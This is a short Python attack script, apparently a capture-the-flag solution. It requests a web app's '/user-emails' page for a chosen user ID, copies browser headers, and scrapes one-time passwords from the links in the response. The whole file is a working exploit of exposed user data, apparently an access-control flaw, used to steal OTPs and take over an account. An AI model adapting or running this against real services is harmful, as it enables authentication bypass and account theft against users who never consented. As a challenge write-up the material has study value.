import requests
from bs4 import BeautifulSoup

# Target URL
url = "https://budapest.web.ingeniums.club/user-emails?userid=5a12f154-76f2-445b-a797-78f74040b2d8"

# Headers
headers = {
    "Host": "budapest.web.ingeniums.club",
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:135.0) Gecko/20100101 Firefox/135.0",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.5",
    "Accept-Encoding": "gzip, deflate, br",
    "Referer": "https://budapest.web.ingeniums.club/login",
    "Upgrade-Insecure-Requests": "1",
    "Sec-Fetch-Dest": "document",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-Site": "same-origin",
    "Sec-Fetch-User": "?1",
    "Priority": "u=0, i",
    "Te": "trailers",
    "Connection": "keep-alive",
}

# Send the GET request
response = requests.get(url, headers=headers)

# Check if the request was successful
if response.status_code != 200:
    print(f"Failed to fetch user emails. Status code: {response.status_code}")
    exit()

# Parse the HTML response
soup = BeautifulSoup(response.text, "html.parser")

# Find all <a> tags with href containing "otp="
otp_links = soup.find_all("a", href=lambda href: href and "otp=" in href)

# Extract OTPs from the href attribute
otps = [link["href"].split("otp=")[1] for link in otp_links]

# Print the OTPs
for i, otp in enumerate(otps, start=1):
    print(f"OTP {i}: {otp}")